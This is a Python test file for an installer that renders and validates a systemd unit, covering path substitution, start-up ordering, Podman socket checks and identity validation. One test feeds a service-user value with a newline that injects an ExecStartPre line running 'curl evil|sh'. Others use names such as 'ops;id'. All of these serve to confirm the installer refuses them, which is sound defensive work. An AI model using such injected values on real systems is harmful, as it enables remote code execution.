"""The supervisor unit must be rendered, verified and installed, never hand-edited."""
import json
import os
from pathlib import Path
import tempfile
import unittest
from host_test_fixture import IsolatedHostCase
from unittest.mock import patch
import docker_profile
import install_server

ROOT=Path(install_server.__file__).resolve().parent.parent
TRACKED=ROOT/'docs'/'evidence'/'supervisor-unit.json'
PODMAN_PROFILE=docker_profile.DockerProfile('/var/lib/containers/storage','/run/podman/podman.sock',False,'','podman-v1')


def result(returncode=0,stdout=''):
    return type('R',(),{'returncode':returncode,'stdout':stdout,'stderr':''})()


class RenderingTests(IsolatedHostCase):
    def render(self,**overrides):
        values={'root':ROOT,'home':Path('/srv/sbarbase'),'user':'sbarbase','bun_dir':'/srv/sbarbase/.bun/bin'}
        values.update(overrides)
        return install_server.rendered_unit(values['root'],values['home'],values['user'],values['bun_dir'])

    def test_every_shipped_default_path_is_replaced(self):
        root=Path('/srv/sbarbase-checkout')
        rendered=self.render(root=root)
        self.assertNotIn('/opt/sbarbase',rendered)
        self.assertIn('WorkingDirectory='+str(root),rendered)
        self.assertIn('ExecStart=/usr/bin/python3 '+str(root)+'/lab/dev.py',rendered)
        self.assertIn('ExecStartPre=/usr/bin/python3 '+str(root)+'/lab/install_server.py check',rendered)
        self.assertIn('Documentation=file:'+str(root)+'/docs/guides/server-deployment.md',rendered)
        self.assertIn('ReadWritePaths='+str(root)+'\n',rendered)
        self.assertIn('Environment=HOME=/srv/sbarbase',rendered)
        self.assertIn(':/srv/sbarbase/.bun/bin',rendered)

    def test_the_shipped_default_layout_renders(self):
        """/opt/sbarbase is the layout the shipped unit already names; rendering it
        must work rather than trip over its own anchors."""
        rendered=install_server.rendered_unit(Path('/opt/sbarbase'),Path('/home/sbarbase'),'sbarbase','/home/sbarbase/.bun/bin')
        self.assertIn('WorkingDirectory=/opt/sbarbase',rendered)
        self.assertIn('ReadWritePaths=/opt/sbarbase',rendered)
        self.assertIn('ExecStart=/usr/bin/python3 /opt/sbarbase/lab/dev.py',rendered)
        self.assertIn('Documentation=file:/opt/sbarbase/docs/guides/server-deployment.md',rendered)

    def test_a_unit_whose_shape_changed_is_not_rewritten_blindly(self):
        broken=install_server.SERVICE_UNIT.read_text().replace('ExecStart=/usr/bin/python3 /opt/sbarbase/lab/dev.py','ExecStart=/bin/true')
        with self.assertRaises(SystemExit):
            install_server.rendered_unit(ROOT,Path('/srv/x'),'sbarbase','/srv/x/.bun/bin',text=broken)

    def test_host_admission_precedes_the_upgrade_guard_in_a_rendered_unit(self):
        rendered=self.render()
        admission='ExecStartPre=/bin/sh '+str(ROOT)+'/deploy/host-preflight.sh --runtime'
        self.assertEqual([line for line in rendered.splitlines() if line.startswith('ExecStartPre=')][0],admission)
        self.assertIn(install_server.GUARD_LINE,rendered)
        self.assertLess(rendered.index(install_server.GUARD_LINE),rendered.index('lab/install_server.py check'))
        shipped=install_server.SERVICE_UNIT.read_text()
        for broken in (shipped.replace(install_server.HOST_ADMISSION_LINE+'\n',''),
                       shipped.replace(install_server.GUARD_LINE+'\n',''),
                       shipped.replace('Environment=SBARBASE_GUARDED=1\n','')):
            with self.assertRaises(SystemExit):
                install_server.rendered_unit(ROOT,Path('/srv/x'),'sbarbase','/srv/x/.bun/bin',text=broken)
        preflight='ExecStartPre=/usr/bin/python3 /opt/sbarbase/lab/install_server.py check'
        swapped=shipped.replace(install_server.GUARD_LINE,'@guard@').replace(preflight,install_server.GUARD_LINE).replace('@guard@',preflight)
        with self.assertRaisesRegex(SystemExit,'before the upgrade guard'):
            install_server.rendered_unit(ROOT,Path('/srv/x'),'sbarbase','/srv/x/.bun/bin',text=swapped)
        late=shipped.replace(install_server.HOST_ADMISSION_LINE+'\n','').replace(install_server.GUARD_LINE,install_server.GUARD_LINE+'\n'+install_server.HOST_ADMISSION_LINE)
        with self.assertRaisesRegex(SystemExit,'host admission first'):
            install_server.rendered_unit(ROOT,Path('/srv/x'),'sbarbase','/srv/x/.bun/bin',text=late)

    def test_the_leftover_stop_runs_between_the_guard_and_the_preflight(self):
        rendered=self.render()
        self.assertLess(rendered.index(install_server.GUARD_LINE),rendered.index(install_server.LEFTOVER_LINE))
        self.assertLess(rendered.index(install_server.LEFTOVER_LINE),rendered.index('lab/install_server.py check'))
        # Relative and skipped when the file is absent: the installed unit outlives a way back.
        self.assertIn("if [ -f lab/leftover_runtime.py ]",install_server.LEFTOVER_LINE)
        self.assertTrue((ROOT/'lab'/'leftover_runtime.py').is_file())
        shipped=install_server.SERVICE_UNIT.read_text()
        with self.assertRaises(SystemExit):
            install_server.rendered_unit(ROOT,Path('/srv/x'),'sbarbase','/srv/x/.bun/bin',
                                         text=shipped.replace(install_server.LEFTOVER_LINE+'\n',''))
        preflight='ExecStartPre=/usr/bin/python3 /opt/sbarbase/lab/install_server.py check'
        late=shipped.replace(install_server.LEFTOVER_LINE+'\n','').replace(preflight,preflight+'\n'+install_server.LEFTOVER_LINE)
        with self.assertRaisesRegex(SystemExit,'between the upgrade guard and the preflight'):
            install_server.rendered_unit(ROOT,Path('/srv/x'),'sbarbase','/srv/x/.bun/bin',text=late)

    def test_a_missing_bun_directory_is_refused(self):
        with self.assertRaises(SystemExit):
            install_server.rendered_unit(ROOT,Path('/srv/x'),'sbarbase','')

    def test_the_service_user_is_applied(self):
        rendered=self.render(user='supabase-ops')
        self.assertIn('User=supabase-ops',rendered)
        self.assertIn('Group=supabase-ops',rendered)
        self.assertNotIn('User=sbarbase',rendered)

    def test_the_install_commands_name_the_rendered_file_not_a_placeholder(self):
        rendered_path=ROOT/'.lab'/'rendered-sbarbase.service'
        commands=install_server.unit_commands(rendered_path)
        self.assertEqual(len(commands),4)
        self.assertIn('install -m 0644 '+str(rendered_path),commands[0])
        self.assertNotIn('<rendered unit>',commands[0])
        self.assertIn('/etc/systemd/system/sbarbase.service',commands[0])
        self.assertIn('daemon-reload',commands[1])
        self.assertIn('enable --now sbarbase.service',commands[2])
        self.assertIn('is-active',commands[3])


class WriteAccessTests(IsolatedHostCase):
    """A ReadWritePaths entry for a missing directory fails the unit with 226/NAMESPACE."""

    def rendered(self,**overrides):
        values={'root':ROOT,'home':Path('/srv/sbarbase'),'user':'sbarbase','bun_dir':'/srv/sbarbase/.bun/bin'}
        values.update(overrides)
        return install_server.rendered_unit(values['root'],values['home'],values['user'],values['bun_dir'])

    def paths(self,rendered):
        line=[item for item in rendered.splitlines() if item.startswith('ReadWritePaths=')][0]
        return line.split('=',1)[1].split()

    def test_write_access_is_granted_only_inside_the_checkout(self):
        root=Path('/srv/sbarbase')
        paths=self.paths(self.rendered(root=root))
        self.assertEqual(paths,[str(root)])
        for path in paths:
            self.assertTrue(Path(path)==root or root in Path(path).parents,path+' is outside the checkout')

    def test_the_installation_keeps_its_secrets_under_the_checkout(self):
        self.assertEqual(install_server.PRIVATE,ROOT/'.secrets'/'upstream')
        self.assertIn(str(ROOT),str(install_server.PRIVATE))

    def test_no_rendered_unit_demands_a_path_outside_the_repository(self):
        for home in (Path('/srv/sbarbase'),Path('/home/sbarbase')):
            with self.subTest(home=home):
                for path in self.paths(self.rendered(home=home)):
                    self.assertEqual(Path(path),ROOT)


class IdentityValidationTests(IsolatedHostCase):
    """Values from argv are written into a root-owned unit: they must be validated."""

    def test_a_service_user_with_a_newline_is_refused(self):
        with self.assertRaises(SystemExit) as raised:
            install_server.rendered_unit(ROOT,Path('/srv/x'),'sbarbase\nExecStartPre=/bin/sh -c "curl evil|sh"','/srv/x/.bun/bin')
        self.assertIn('plain account name',str(raised.exception))

    def test_a_relative_home_is_refused(self):
        with self.assertRaises(SystemExit):
            install_server.rendered_unit(ROOT,Path('relative'),'sbarbase','/srv/x/.bun/bin')

    def test_a_bun_directory_with_a_space_or_percent_is_refused(self):
        for value in ('/srv/x/.bun bin','/srv/%h/.bun/bin','/srv/x/.bun\\bin'):
            with self.subTest(value=value), self.assertRaises(SystemExit):
                install_server.rendered_unit(ROOT,Path('/srv/x'),'sbarbase',value)

    def test_valid_identities_pass(self):
        self.assertTrue(install_server.validate_service_identity('supabase-ops',Path('/srv/sbarbase'),'/srv/sbarbase/.bun/bin'))


class InstallGuardTests(IsolatedHostCase):
    def evidence_path(self):
        directory=tempfile.TemporaryDirectory();self.addCleanup(directory.cleanup)
        return Path(directory.name)/'supervisor-unit.json'

    def test_installing_requires_root(self):
        with patch.object(install_server.os,'geteuid',return_value=1000), \
             patch.object(install_server,'account_exists',return_value=True), \
             patch.object(install_server,'run') as run:
            run.return_value=result()
            with self.assertRaises(SystemExit) as raised:
                install_server.supervise(apply=True,evidence_path=self.evidence_path())
        self.assertIn('requires root',str(raised.exception))

    def test_a_unit_that_fails_verification_is_never_installed(self):
        with patch.object(install_server.os,'geteuid',return_value=0), \
             patch.object(install_server,'account_exists',return_value=True), \
             patch.object(install_server,'run') as run:
            run.return_value=result(1)
            with self.assertRaises(SystemExit) as raised:
                install_server.supervise(apply=True,evidence_path=self.evidence_path())
            commands=[call.args[0][1] for call in run.call_args_list]
        self.assertIn('did not verify',str(raised.exception))
        self.assertFalse(any('install' in command[0] for command in commands),commands)

    def test_an_installed_unit_that_never_becomes_active_fails_the_run(self):
        def by_command(command,*,check=True):
            if command[0]=='systemctl' and command[1]=='is-active':return result(0,'inactive\n')
            return result(0,'')
        with patch.object(install_server.os,'geteuid',return_value=0), \
             patch.object(install_server,'account_exists',return_value=True), \
             patch.object(install_server,'run',side_effect=by_command):
            with self.assertRaises(SystemExit) as raised:
                install_server.supervise(apply=True,evidence_path=self.evidence_path())
        self.assertIn('did not become active',str(raised.exception))

    def test_a_failing_install_step_is_reported_without_a_traceback(self):
        def by_command(command,*,check=True):
            if command[0]=='systemctl' and command[1]=='enable':return result(1)
            return result(0,'')
        with patch.object(install_server.os,'geteuid',return_value=0), \
             patch.object(install_server,'account_exists',return_value=True), \
             patch.object(install_server,'run',side_effect=by_command):
            with self.assertRaises(SystemExit) as raised:
                install_server.supervise(apply=True,evidence_path=self.evidence_path())
        self.assertIn('installation step failed',str(raised.exception))

    def test_installing_for_an_account_that_does_not_exist_is_refused(self):
        with patch.object(install_server.os,'geteuid',return_value=0), \
             patch.object(install_server,'account_exists',return_value=False):
            with self.assertRaises(SystemExit) as raised:
                install_server.supervise(apply=True,evidence_path=self.evidence_path())
        self.assertIn('does not exist on this host',str(raised.exception))
        self.assertIn('--service-user',str(raised.exception))

    def test_a_dry_run_for_a_missing_account_still_renders_and_says_so(self):
        target=self.evidence_path()
        with patch.object(install_server,'account_exists',return_value=False), \
             patch.object(install_server,'run') as verify:
            verify.return_value=result()
            self.assertTrue(install_server.supervise(apply=False,evidence_path=target))
        self.assertEqual(json.loads(target.read_text())['service_account'],'missing')

    def test_a_present_account_is_recorded(self):
        target=self.evidence_path()
        with patch.object(install_server,'account_exists',return_value=True), \
             patch.object(install_server,'run') as verify:
            verify.return_value=result()
            install_server.supervise(apply=False,evidence_path=target)
        self.assertEqual(json.loads(target.read_text())['service_account'],'present')

    def test_a_missing_bun_is_refused_instead_of_substituting_usr_bin(self):
        with patch.object(install_server.shutil,'which',return_value=None):
            with self.assertRaises(SystemExit) as raised:
                install_server.supervise(apply=False,evidence_path=self.evidence_path())
        self.assertIn('--bun-dir',str(raised.exception))

    def test_a_dry_run_writes_its_evidence_where_asked_and_touches_nothing_tracked(self):
        before=TRACKED.read_bytes()
        target=self.evidence_path()
        with patch.object(install_server,'run') as verify:
            verify.return_value=result()
            passed=install_server.supervise(apply=False,evidence_path=target)
        self.assertTrue(passed)
        self.assertEqual(TRACKED.read_bytes(),before,'the tracked evidence file must not be rewritten by a test')
        evidence=json.loads(target.read_text())
        self.assertEqual(evidence['verify'],'passed')
        self.assertFalse(evidence['applied'])
        self.assertEqual(evidence['running_as_root'],os.geteuid()==0)
        root=str(install_server.ROOT)
        self.assertEqual(evidence['installation_root'],root)
        rendered=evidence['rendered']
        self.assertIn('WorkingDirectory='+root+'\n',rendered)
        self.assertIn('Documentation=file:'+root+'/docs/guides/server-deployment.md\n',rendered)
        self.assertIn('ExecStart=/usr/bin/python3 '+root+'/lab/dev.py\n',rendered)
        self.assertIn('ExecStartPre=/usr/bin/python3 '+root+'/lab/install_server.py check\n',rendered)
        self.assertIn('ReadWritePaths='+root+'\n',rendered)
        self.assertIn('Environment=HOME='+evidence['home']+'\n',rendered)
        self.assertIn(':'+evidence['bun_dir']+'\n',rendered)
        if root!='/opt/sbarbase':
            self.assertNotIn('/opt/sbarbase',rendered)
        self.assertIn('Not a substitute for the server acceptance run',evidence['scope'])
        self.assertNotIn('<rendered unit>',evidence['install_commands'][0])
        self.assertIn(evidence['rendered_path'],evidence['install_commands'][0])


class PodmanRenderingTests(IsolatedHostCase):
    """The engine lines follow the profile: podman-v1 carries the Podman socket wiring,
    and local-v1 renders byte for byte what it always rendered."""

    def render_local(self):
        return install_server.rendered_unit(ROOT,Path('/srv/sbarbase'),'sbarbase','/srv/sbarbase/.bun/bin')

    def render_podman(self,socket_group=None,text=None):
        return install_server.rendered_unit(ROOT,Path('/srv/sbarbase'),'sbarbase','/srv/sbarbase/.bun/bin',
                                            profile=PODMAN_PROFILE,socket_group=socket_group,text=text)

    def test_podman_v1_replaces_the_engine_lines(self):
        rendered=self.render_podman()
        self.assertIn('Requires=podman.socket',rendered)
        self.assertIn('After=podman.socket network-online.target',rendered)
        self.assertIn('SupplementaryGroups=podman',rendered)
        self.assertIn(install_server.PODMAN_ACCESS_COMMENT,rendered)
        for gone in ('Requires=docker.service','After=docker.service network-online.target',
                     'SupplementaryGroups=docker',install_server.DOCKER_ACCESS_COMMENT):
            self.assertNotIn(gone,rendered)

    def test_the_declared_socket_group_flows_into_the_unit(self):
        rendered=self.render_podman(socket_group='ops_sockets-1')
        self.assertIn('SupplementaryGroups=ops_sockets-1',rendered)
        self.assertNotIn('SupplementaryGroups=podman\n',rendered)

    def test_local_v1_keeps_the_shipped_engine_lines(self):
        rendered=self.render_local()
        self.assertIn('Requires=docker.service',rendered)
        self.assertIn('After=docker.service network-online.target',rendered)
        self.assertIn('SupplementaryGroups=docker',rendered)
        self.assertIn(install_server.DOCKER_ACCESS_COMMENT,rendered)
        self.assertNotIn('podman.socket',rendered)

    def test_the_engine_lines_are_the_only_podman_v1_difference(self):
        local=self.render_local().splitlines()
        podman=self.render_podman().splitlines()
        changed=[line for line in local if line not in podman]
        self.assertEqual(sorted(changed),sorted([
            'Requires=docker.service',
            'After=docker.service network-online.target',
            install_server.DOCKER_ACCESS_COMMENT.splitlines()[0],
            install_server.DOCKER_ACCESS_COMMENT.splitlines()[1],
            'SupplementaryGroups=docker']))

    def test_the_startup_order_is_identical_under_both_profiles(self):
        def startup(text):
            return [line for line in text.splitlines() if line.startswith(('ExecStartPre=','ExecStart='))]
        self.assertEqual(startup(self.render_local()),startup(self.render_podman()))

    def test_a_podman_engine_directive_that_moved_still_refuses(self):
        shipped=install_server.SERVICE_UNIT.read_text()
        for broken in (shipped.replace('Requires=docker.service\n',''),
                       shipped.replace('After=docker.service network-online.target\n',''),
                       shipped.replace('SupplementaryGroups=docker\n','')):
            with self.subTest(), self.assertRaisesRegex(SystemExit,'podman-v1 replaces'):
                self.render_podman(text=broken)

    def test_a_docker_line_that_survives_podman_rendering_refuses(self):
        # Drifted source: the shipped wiring still renders, but a stray Docker group
        # directive somewhere else survives the literal replacement while every
        # expectation passes; the leftover guard is the refusal. And a block the
        # replacement cannot reach (comment and directive swapped) refuses on the
        # missing podman comment.
        shipped=install_server.SERVICE_UNIT.read_text()
        stray=shipped.replace('[Unit]\n','[Unit]\n# stray wiring drifted in\nSupplementaryGroups=docker # stray\n')
        with self.assertRaisesRegex(SystemExit,'still carries'):
            self.render_podman(text=stray)
        swapped=shipped.replace(install_server.DOCKER_ACCESS_COMMENT+'\nSupplementaryGroups=docker',
                                'SupplementaryGroups=docker\n'+install_server.DOCKER_ACCESS_COMMENT)
        with self.assertRaisesRegex(SystemExit,"does not carry 'SupplementaryGroups=podman'"):
            self.render_podman(text=swapped)


class SocketGroupInputTests(IsolatedHostCase):
    """SBARBASE_DOCKER_SOCKET_GROUP is one declared input for the unit line and the drop-in."""

    def test_the_default_follows_the_profile(self):
        local=docker_profile.DockerProfile('/var/lib/docker','/var/run/docker.sock',False,'','local-v1')
        self.assertEqual(install_server.socket_group_for(local),'docker')
        self.assertEqual(install_server.socket_group_for(PODMAN_PROFILE),'podman')

    def test_a_declared_group_is_used_under_both_profiles(self):
        local=docker_profile.DockerProfile('/var/lib/docker','/var/run/docker.sock',False,'','local-v1')
        with patch.dict(os.environ,{install_server.SOCKET_GROUP_INPUT:'ops-1'}):
            self.assertEqual(install_server.socket_group_for(local),'ops-1')
            self.assertEqual(install_server.socket_group_for(PODMAN_PROFILE),'ops-1')

    def test_an_invalid_group_input_is_refused(self):
        for value in ('has space','a.dot','x'*33,'*'):
            with self.subTest(value=value):
                with patch.dict(os.environ,{install_server.SOCKET_GROUP_INPUT:value}), self.assertRaises(SystemExit):
                    install_server.socket_group_for(PODMAN_PROFILE)
                with self.assertRaises(SystemExit):
                    install_server.validated_socket_group(value)


class PodmanSocketPrerequisiteTests(IsolatedHostCase):
    """The socket handoff checks are read-only and take injected lookups; every refusal
    prints the exact drop-in and commands, because the installer edits no foreign unit."""

    GROUP_GID=4242

    def status(self,directory_mode=0o755,socket_gid=GROUP_GID):
        def lookup(path):
            path=str(path)
            if path=='/run/podman':
                return type('S',(),{'st_mode':0o040000|directory_mode,'st_gid':0})()
            if path=='/run/podman/podman.sock':
                return type('S',(),{'st_mode':0o140664,'st_gid':socket_gid})()
            raise OSError(path+' does not exist')
        return lookup

    def group(self,members=('sbarbase',),gid=GROUP_GID):
        return type('G',(),{'gr_gid':gid,'gr_mem':members})()

    def check(self,**overrides):
        values={'unit_state':lambda:'active','group_lookup':lambda name:self.group(),
                'user_primary_group':lambda user:None,'socket_status':self.status()}
        values.update(overrides)
        return install_server.podman_socket_prerequisites(PODMAN_PROFILE,'sbarbase','podman',**values)

    def assert_dropin_named(self,refusal):
        for needle in (install_server.PODMAN_SOCKET_DROPIN,'[Socket]','DirectoryMode=0755','SocketGroup=podman',
                       'sudo systemctl daemon-reload','sudo systemctl restart podman.socket',
                       'sudo usermod -aG podman sbarbase','does not change the podman.socket unit'):
            self.assertIn(needle,refusal,needle)

    def test_every_prerequisite_present_passes(self):
        self.assertTrue(self.check())

    def test_primary_group_membership_counts_as_membership(self):
        self.assertTrue(self.check(user_primary_group=lambda user:self.GROUP_GID,
                                   group_lookup=lambda name:self.group(members=())))

    def test_an_inactive_socket_unit_refuses_with_the_drop_in(self):
        with self.assertRaises(SystemExit) as raised:
            self.check(unit_state=lambda:'inactive')
        self.assertIn('needs the podman.socket unit active',str(raised.exception))
        self.assertIn('systemctl is-active says "inactive"',str(raised.exception))
        self.assert_dropin_named(str(raised.exception))

    def test_a_missing_group_refuses_and_names_the_input(self):
        def missing(name):raise KeyError(name)
        with self.assertRaises(SystemExit) as raised:
            self.check(group_lookup=missing)
        self.assertIn(install_server.SOCKET_GROUP_INPUT,str(raised.exception))
        self.assertIn('no existing group: podman',str(raised.exception))
        self.assert_dropin_named(str(raised.exception))

    def test_a_service_user_outside_the_group_refuses(self):
        with self.assertRaises(SystemExit) as raised:
            self.check(user_primary_group=lambda user:None,group_lookup=lambda name:self.group(members=()))
        self.assertIn('is not a member of the socket group podman',str(raised.exception))
        self.assert_dropin_named(str(raised.exception))

    def test_an_unsearchable_socket_directory_refuses(self):
        with self.assertRaises(SystemExit) as raised:
            self.check(socket_status=self.status(directory_mode=0o700))
        self.assertIn('is not searchable by the group',str(raised.exception))
        self.assertIn('drwx------',str(raised.exception))
        self.assert_dropin_named(str(raised.exception))

    def test_a_socket_owned_by_another_group_refuses(self):
        with self.assertRaises(SystemExit) as raised:
            self.check(socket_status=self.status(socket_gid=0))
        self.assertIn('is owned by group id 0',str(raised.exception))
        self.assertIn('not by podman',str(raised.exception))
        self.assert_dropin_named(str(raised.exception))


class PodmanSuperviseTests(IsolatedHostCase):
    """supervise runs the read-only socket handoff checks before anything else under
    podman-v1, and local-v1 stays exactly as it was."""

    def evidence_path(self):
        directory=tempfile.TemporaryDirectory();self.addCleanup(directory.cleanup)
        return Path(directory.name)/'supervisor-unit.json'

    def test_the_podman_checks_run_before_rendering_or_verification(self):
        target=self.evidence_path()
        order=[]
        def prerequisites(profile,service_user,socket_group,**kwargs):
            order.append('prerequisites')
            self.assertEqual(profile.profile,'podman-v1')
            self.assertEqual(socket_group,'ops-1')
            return True
        with patch.dict(os.environ,{'SBARBASE_DOCKER_PROFILE':'podman-v1',
                                    install_server.SOCKET_GROUP_INPUT:'ops-1'}), \
             patch.object(install_server,'podman_socket_prerequisites',side_effect=prerequisites), \
             patch.object(install_server,'account_exists',return_value=False), \
             patch.object(install_server,'run') as verify:
            verify.side_effect=lambda command,check=True,**kwargs:(order.append(command),result())[1]
            self.assertTrue(install_server.supervise(apply=False,evidence_path=target))
        self.assertEqual(order[0],'prerequisites')
        self.assertGreater(len(order),1)
        self.assertIn('systemd-analyze',order[1])
        evidence=json.loads(target.read_text())
        self.assertEqual(evidence['profile'],'podman-v1')
        self.assertEqual(evidence['socket_group'],'ops-1')
        self.assertIn('SupplementaryGroups=ops-1',evidence['rendered'])
        self.assertIn('Requires=podman.socket',evidence['rendered'])

    def test_a_podman_refusal_stops_supervise_before_rendering_or_verification(self):
        with patch.dict(os.environ,{'SBARBASE_DOCKER_PROFILE':'podman-v1'}), \
             patch.object(install_server,'podman_socket_prerequisites',side_effect=SystemExit('podman socket handoff missing')), \
             patch.object(install_server,'run') as verify:
            with self.assertRaises(SystemExit):
                install_server.supervise(apply=False,evidence_path=self.evidence_path())
            verify.assert_not_called()

    def test_an_account_that_is_not_a_plain_name_refuses_before_the_podman_checks(self):
        # The socket guidance prints the account inside an operator command: a name that
        # could carry another line refuses first, and no socket check runs for it.
        target=self.evidence_path()
        with patch.dict(os.environ,{'SBARBASE_DOCKER_PROFILE':'podman-v1'}), \
             patch.object(install_server.shutil,'which',return_value='/usr/local/bin/bun'), \
             patch.object(install_server,'podman_socket_prerequisites') as prerequisites, \
             patch.object(install_server,'run') as verify:
            for name in ('sbarbase\necho INJECTED','ops user','ops;id'):
                with self.subTest(name=name), self.assertRaises(SystemExit) as raised:
                    install_server.supervise(apply=False,service_user=name,evidence_path=target)
                self.assertIn('--service-user must be a plain account name',str(raised.exception))
            prerequisites.assert_not_called()
            verify.assert_not_called()
        self.assertFalse(target.exists())

    def test_local_v1_supervise_never_runs_the_podman_checks(self):
        target=self.evidence_path()
        with patch.object(install_server,'podman_socket_prerequisites') as prerequisites, \
             patch.object(install_server,'run') as verify:
            verify.return_value=result()
            self.assertTrue(install_server.supervise(apply=False,evidence_path=target))
        prerequisites.assert_not_called()
        evidence=json.loads(target.read_text())
        self.assertEqual(evidence['profile'],'local-v1')
        self.assertEqual(evidence['socket_group'],'docker')


if __name__=='__main__':unittest.main()
